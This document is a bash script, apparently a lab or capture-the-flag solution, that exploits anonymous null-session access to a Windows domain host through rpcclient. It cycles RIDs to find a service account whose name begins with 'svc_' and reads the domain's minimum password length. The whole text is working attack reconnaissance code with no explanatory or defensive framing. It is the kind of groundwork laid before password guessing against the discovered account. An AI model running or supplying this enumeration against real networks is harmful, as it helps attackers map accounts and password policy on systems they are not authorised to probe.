#!/bin/bash

TARGET="files.carmichael.lab"
DOMAIN="CARMICHAEL"
RID_START=1000
RID_END=1100

SID_BASE=$(rpcclient -U "" -N "${TARGET}" -c "lookupdomain ${DOMAIN}" 2>/dev/null \
    | grep -oE 'S-1-5-21-[0-9]+-[0-9]+-[0-9]+')

ACCOUNT=""
for rid in $(seq "${RID_START}" "${RID_END}"); do
    LINE=$(rpcclient -U "" -N "${TARGET}" -c "lookupsids ${SID_BASE}-${rid}" 2>/dev/null)
    NAME=$(echo "${LINE}" | grep -i "svc_" | awk -F'\\\\' '{print $2}' | awk '{print $1}')
    if [[ -n "${NAME}" ]]; then
        ACCOUNT="${DOMAIN}\\${NAME}"
        break
    fi
done

MIN_LEN=$(rpcclient -U "" -N "${TARGET}" -c "getdompwinfo" 2>/dev/null \
    | grep -i "min_password_length" \
    | grep -oE '[0-9]+')

echo "${ACCOUNT}"
echo "${MIN_LEN}"
